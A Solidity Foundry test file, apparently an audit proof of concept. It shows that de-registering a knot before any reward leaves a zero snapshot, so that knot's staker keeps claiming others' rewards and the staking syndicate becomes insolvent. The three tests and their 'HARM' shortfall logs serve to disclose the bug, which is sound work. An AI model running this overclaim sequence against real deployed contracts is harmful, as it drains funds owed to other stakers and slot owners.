// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "./Defaults.sol";
import { MockERC20 } from "contracts/testing/MockERC20.sol";
import { SyndicateMock } from "contracts/testing/syndicate/SyndicateMock.sol";

/// Items r1be2bc-s09 / r1be2bc-d01: a knot de-registered while accumulatedETHPerFreeFloatingShare == 0 stores a zero
/// snapshot, and _getCorrectAccumulatedETHPerFreeFloatingShareForBLSPublicKey falls back to the live global index, so
/// its stakers (whose shares were removed from totalFreeFloatingShares) keep claiming -> syndicate becomes insolvent.
contract SyndicateZeroSnapshotTest is Defaults {
    address alice;
    address bob;
    address anyone;

    function _setup(uint256 aliceStake, uint256 bobStake) internal returns (SyndicateMock syndicate) {
        MockERC20 sETH;
        (syndicate, sETH) = _deployDefaults();
        alice = makeAddr("alice");
        bob = makeAddr("bob");
        anyone = makeAddr("anyone");

        // fund stakers with sETH (out-of-scope token)
        vm.startPrank(accountOne);
        sETH.transfer(alice, aliceStake);
        sETH.transfer(bob, bobStake);
        vm.stopPrank();

        // routine op: owner registers a second knot
        bytes[] memory k2 = new bytes[](1); k2[0] = blsPubKeyTwo;
        vm.prank(admin);
        syndicate.registerKnotsToSyndicate(k2);

        bytes[] memory k1 = new bytes[](1); k1[0] = blsPubKeyOne;
        uint256[] memory a = new uint256[](1);

        vm.startPrank(alice);
        sETH.approve(address(syndicate), aliceStake);
        a[0] = aliceStake;
        syndicate.stake(k1, a, alice);
        vm.stopPrank();

        vm.startPrank(bob);
        sETH.approve(address(syndicate), bobStake);
        a[0] = bobStake;
        syndicate.stake(k2, a, bob);
        vm.stopPrank();
    }

    function _rewardsAndClaims(SyndicateMock syndicate, uint256 rewards) internal returns (uint256 shortfall) {
        vm.deal(anyone, rewards);
        vm.prank(anyone);
        (bool ok,) = payable(address(syndicate)).call{value: rewards}("");
        require(ok);

        bytes[] memory k1 = new bytes[](1); k1[0] = blsPubKeyOne;
        bytes[] memory k2 = new bytes[](1); k2[0] = blsPubKeyTwo;

        vm.prank(alice);
        syndicate.claimAsStaker(alice, k1);
        vm.prank(bob);
        syndicate.claimAsStaker(bob, k2);

        vm.prank(anyone);
        syndicate.updateCollateralizedSlotOwnersAccruedETH(blsPubKeyOne);
        vm.prank(anyone);
        syndicate.updateCollateralizedSlotOwnersAccruedETH(blsPubKeyTwo);

        // outstanding liabilities to collateralized SLOT owners vs ETH left in the syndicate
        uint256 owed =
            syndicate.accruedEarningPerCollateralizedSlotOwnerOfKnot(blsPubKeyOne, accountTwo)
            - syndicate.claimedPerCollateralizedSlotOwnerOfKnot(blsPubKeyOne, accountTwo)
            + syndicate.accruedEarningPerCollateralizedSlotOwnerOfKnot(blsPubKeyTwo, accountFour)
            - syndicate.claimedPerCollateralizedSlotOwnerOfKnot(blsPubKeyTwo, accountFour);
        uint256 bal = address(syndicate).balance;
        shortfall = owed > bal ? owed - bal : 0;
    }

    function _deRegisterKnotOne(SyndicateMock syndicate) internal {
        bytes[] memory k1 = new bytes[](1); k1[0] = blsPubKeyOne;
        vm.prank(admin);
        syndicate.deRegisterKnots(k1); // routine op
    }

    /// (a) knot one de-registered before any reward -> alice still drains free-floating rewards meant for bob's knot
    function test_zeroSnapshot_overclaim() public {
        SyndicateMock syndicate = _setup(4 ether, 12 ether);
        _deRegisterKnotOne(syndicate);
        assertEq(syndicate.lastAccumulatedETHPerFreeFloatingShare(blsPubKeyOne), 0);

        uint256 aliceBefore = alice.balance;
        uint256 shortfall = _rewardsAndClaims(syndicate, 10 ether);
        assertGt(alice.balance - aliceBefore, 0, "de-registered staker got paid");
        assertGt(shortfall, 0);
        emit log_named_uint("ALICE_CLAIMED", alice.balance - aliceBefore);
        emit log_named_uint("HARM", shortfall);
    }

    /// (b) control: no de-registration -> syndicate stays solvent
    function test_zeroSnapshot_control() public {
        SyndicateMock syndicate = _setup(4 ether, 12 ether);
        uint256 shortfall = _rewardsAndClaims(syndicate, 10 ether);
        assertEq(shortfall, 0);
        emit log_named_uint("HARM", shortfall);
    }

    /// (c) defaults: same attack on the repo's default deployment (equal 12 sETH stakes)
    function test_zeroSnapshot_defaults() public {
        SyndicateMock syndicate = _setup(12 ether, 12 ether);
        _deRegisterKnotOne(syndicate);
        uint256 shortfall = _rewardsAndClaims(syndicate, 10 ether);
        assertGt(shortfall, 0);
        emit log_named_uint("HARM", shortfall);
        emit log_named_uint("VALUE", 10 ether);
    }
}
